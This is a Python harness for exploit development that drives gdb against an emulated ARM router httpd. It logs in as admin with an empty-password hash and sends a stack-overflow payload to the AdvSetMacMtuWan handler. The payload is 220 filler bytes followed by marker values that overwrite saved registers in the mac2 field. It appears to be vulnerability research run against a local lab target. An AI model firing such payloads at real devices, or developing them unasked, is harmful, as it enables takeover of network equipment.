#!/usr/bin/env python3
"""Drive gdb against httpd-under-gdbserver while firing HTTP requests."""
import hashlib, subprocess, sys, time
import requests

CMDS = [
    'set pagination off',
    'set architecture arm',
    'target remote :1235',
    'b *0x74430',
    'b *0x7345c',
    'continue',
    'printf "=== HIT 0x74430 or 0x7345c ===\\n"',
    'info registers pc sp fp r0 r1 r2 r3',
    'x/8i $pc',
    'continue',
    'printf "=== second stop ===\\n"',
    'info registers pc sp fp lr r0 r1 r2 r3 r4 r5',
    'x/8i $pc-16',
    'bt',
]

if __name__ == '__main__':
    cmd = subprocess.Popen(
        ['gdb-multiarch', '-q'] + sum([['-ex', c] for c in CMDS], []),
        stdout=open('/tmp/gdb_run.log', 'wb'), stderr=subprocess.STDOUT,
        env={'LD_LIBRARY_PATH': '/usr/lib/x86_64-linux-gnu', 'PATH': '/usr/bin:/bin'})
    time.sleep(7)

    s = requests.Session()
    r = s.post('http://127.0.0.1:8080/login/Auth',
               data={'username': 'admin', 'password': hashlib.md5(b'').hexdigest()},
               timeout=8, allow_redirects=False)
    ck = r.headers.get('Set-Cookie', '').split(';')[0]
    print('login:', r.status_code, ck, flush=True)
    s.headers['Cookie'] = ck

    payload_len = int(sys.argv[1]) if len(sys.argv) > 1 else 0
    data = {'SET': 'a'}
    if payload_len:
        import struct
        pad = payload_len
        data['mac2'] = b'A' * 220 + struct.pack('<II', 0x42424242, 0x43434343) + b'D' * pad
    try:
        r = s.post('http://127.0.0.1:8080/goform/AdvSetMacMtuWan', data=data, timeout=25)
        print('handler:', r.status_code, r.text[:120], flush=True)
    except Exception as e:
        print('handler:', type(e).__name__, flush=True)
    time.sleep(6)
    cmd.terminate()
    try:
        cmd.wait(timeout=3)
    except Exception:
        cmd.kill()
